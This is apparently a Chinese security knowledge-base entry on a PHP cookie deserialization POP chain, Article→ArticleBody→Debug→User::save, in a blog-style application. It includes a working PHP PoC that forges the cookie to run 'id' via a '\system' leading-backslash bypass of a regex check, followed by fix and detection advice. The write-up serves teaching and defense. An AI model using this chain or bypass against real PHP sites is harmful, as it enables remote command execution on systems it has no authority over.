---
id: web-php-deserialization-tostring-articlebody-debug-user-save-rce
title: PHP __toString 链 RCE：Cookie 反序列化 Article→ArticleBody→Debug→User::save 动态函数调用（echo $r->body->title 触发）
type: scenario
domain: web
path: web/php/deserialization
technique: php-tostring-chain-article-articlebody-debug-user-save
tags:
- php
- deserialization
- pop-chain
- tostring
- magic-methods
- cookie
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1370
  verified_at: '2026-12-18T17:47:41+08:00'
  notes: 已对照原文及 10 张图核对：MyCookie 的 base64_decode(strrev($_COOKIE['e']))+explode(|) 与 count==2 时 unserialize($arr[1])、restore() 返回 article、blog.php 的 if(isset($_COOKIE['e'])) 调用与 print_title($r)、Article::__toString 的 $str .= $this->body、ArticleBody::__toString 的 htmlentities($this->title)、Debug::__toString 调 fm->save()、User::save 的 preg_match(/^[a-z]/is) 与 \system 前导反斜杠变量函数调用（图 06 实测 ls 输出）均一致；对象图层次（直接序列化 Debug 失败、需 Article->body->title 三层）与原文叙述一致；未设 affected_versions 正确；dedup 候选 8 个均 related、非同链
url: /docs/web/php/deserialization/web-php-deserialization-tostring-articlebody-debug-user-save-rce/
draft: false
kb_aliases:
- Cookie e 反序列化
- Article __toString 链
- ArticleBody htmlentities 触发 __toString
- Debug __toString User save
- MyCookie restore 反序列化
- 博客系统 POP 链
---

## 一句话结论

当博客程序把 `$_COOKIE['e']`（strrev+base64 解码，格式 `uid|serialize`）在 `MyCookie` 里 `unserialize` 并 `restore()` 返回对象、随后 `print_title($r)` 执行 `echo $r->body->title` 时，可构造 `Article{body: ArticleBody{title: Debug{fm: User}}}` 三层 `__toString` 链：`Article::__toString` 的 `$str .= $this->body` 触发 `ArticleBody::__toString`，其 `htmlentities($this->title)` 再触发 `Debug::__toString`，Debug 调 `$this->fm->save()` 走到 `User::save()` 的 `($this->func)($this->data)`；配 `func="\system"` 绕过 `/^[a-z]/is` 检查即完成命令执行。

## 原理

- **入口（Cookie 任意反序列化）**：`MyCookie::__construct()` 取 `$_COOKIE['e']`，`base64_decode(strrev($enc))` 后 `explode("|", $dec)`；`count($arr) === 2` 时 `$this->uid = $arr[0]; $obj = unserialize($arr[1]); $this->article = $obj;`；`restore()` 在 uid 与 article 非空时返回该对象。故 Cookie 形如 `strrev(base64_encode("1|".serialize($obj)))`。
- **触发点**：`blog.php` 中 `if(isset($_COOKIE['e'])) { $myck = new MyCookie(); $r = $myck->restore(); }`，模板里 `print_title($r)` 的定义是 `echo $r->body->title;`（lib_common.php 第 99 行）——echo 对象触发 `__toString`。
- **三层 __toString 链**：
  - `Article::__toString()`：`$str = ''; $str .= $this->body; return $str;` → 拼接把 public `$body` 转字符串，触发 `ArticleBody::__toString()`。
  - `ArticleBody::__toString()`：`$str .= "<h2 style='color:#63ff00'>" . htmlentities($this->title) . "</h2>";` → `htmlentities` 要字符串，public `$title` 上的对象被转字符串，触发其 `__toString()`。
  - `Debug::__toString()`：调用 `$this->fm->save()`（`$fm` 放 User 对象）。
  - `User::save()`：`if(preg_match("/^[a-z]/is", $this->func)) { if($this->func === "shell_exec") { ... escapeshellarg ... } } else { ($this->func)($this->data); }`。`func = "\system"` 以反斜杠开头，不匹配 `/^[a-z]/i`，进入 else 的受限为零的变量函数调用，`(\system)($data)` 即 `system($data)`（PHP 全局命名空间）。
- **对象图层次必须对**：`print_title` 取 `$r->body->title`，所以顶层必须是 `Article`（`$r`），其 `body` 为 `ArticleBody`、`title` 为 `Debug`。若直接把 `Debug` 序列化当 `$r`，`$r->body->title` 取不到，链断——原文作者第一次 EXP 就是这样失败，后照官方 EXP 改为 Article→ArticleBody→Debug 才打通。
- **验证**：原文本地 `$func='\system'; $data='ls'; ($func)($data);` 输出目录列表，证明前导反斜杠的变量函数调用成立。

## 触发条件

- 存在可控 `unserialize()`（本例为 Cookie `e`：`strrev`+`base64`，值 `uid|serialize`），类可自动加载且未设 `allowed_classes` 限制。
- 触发点对返回对象做字符串上下文操作：`echo $r->body->title`（`$r` 需为 Article，`body`/`title` 为 public）。
- 对象图属性可写：`Article::$body`、`ArticleBody::$title`、`Debug::$fm`、`User::$func/$data`。
- 函数名校验是 `preg_match("/^[a-z]/is", $func)` 这类“首字符字母”判断，可用 `\` 前缀绕过。

## 利用步骤

1. 源码审计：确认 Cookie 解码/反序列化入口（`MyCookie`）与 `print_title($r)` 的 `echo $r->body->title`。
2. 找 `__toString`/`__destruct` 可串联类：`Article.__toString → $this->body`、`ArticleBody.__toString → htmlentities($this->title)`、`Debug.__toString → $this->fm->save()`、`User::save → ($this->func)($this->data)`。
3. 构造对象图：`Article->body = ArticleBody`，`ArticleBody->title = Debug`，`Debug->fm = User`，`User->func = "\\system"`，`User->data = "id"`。
4. 序列化前拼 `1|`，再 `base64_encode`、`strrev`，写入 Cookie `e`。
5. 访问带该 Cookie 的 `blog.php`/页面，触发 `print_title` → 链执行 → 命令回显/写入。

## PoC

```php
<?php
include("lib/class_article.php");
include("lib/class_articlebody.php");
include("lib/class_cookie.php");
include("lib/class_user.php");
include("lib/class_debug.php");

$title = new Debug();
$title->fm = new User();
$title->fm->func = "\\system";
$title->fm->data = "id";
$content = "foo";
$body = new ArticleBody($title, $content);
$art = new Article("foo", "bar");
$art->body = $body;

echo strrev(base64_encode("1|".serialize($art)));
```

输出即 Cookie `e` 的值；请求博客页面触发（原文用 `dir` 验证命令执行）。

## 变体与关联

- 同类“字符串函数触发 __toString”的 POP 链：[[web-php-deserialization-destruct-tostring-htmlspecialchars-file-read]]（htmlspecialchars 触发 __toString，终点是文件读取）。
- 前导反斜杠绕过函数名检查：[[web-php-rce-call-user-func-leading-backslash-blacklist-bypass]]（in_array 精确黑名单 + call_user_func）、[[web-php-rce-preg-match-fail-open-backslash-create-function]]（preg_match 白名单失配即执行 + `\create_function`）；本链把检查换成正则 `^[a-z]`、else 分支调用换成变量函数 `($func)($data)`。
- 其他 __toString 链：[[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]、[[web-php-deserialization-pop-wakeup-tostring-system-rce]]。
- 边界：`htmlentities` 对对象触发 `__toString` 依赖对象实现了 `__toString`（PHP 7.4+/8 的 Stringable 亦可）；类属性名/可见性须与源码一致。

## 检测与防御

- 修复：Cookie 内容改 JSON + 签名，或 `unserialize($data, ['allowed_classes' => false/白名单])`；不要把对象直接 echo/传给字符串函数；`User::save` 这种“非字母开头就能任意调用”的分支应删除，改为函数名白名单；校验时先 `ltrim($func, '\\')`。
- 检测：Cookie 出现长 base64（strrev 后）且解码含 `|O:` / `O:`；WAF/日志匹配 `\system`、`\passthru` 等前导反斜杠函数名；PHP 日志出现 `unserialize` 异常。
- 加固：`disable_functions` 限制 `system` 等；错误页不回显反序列化异常与对象结构。
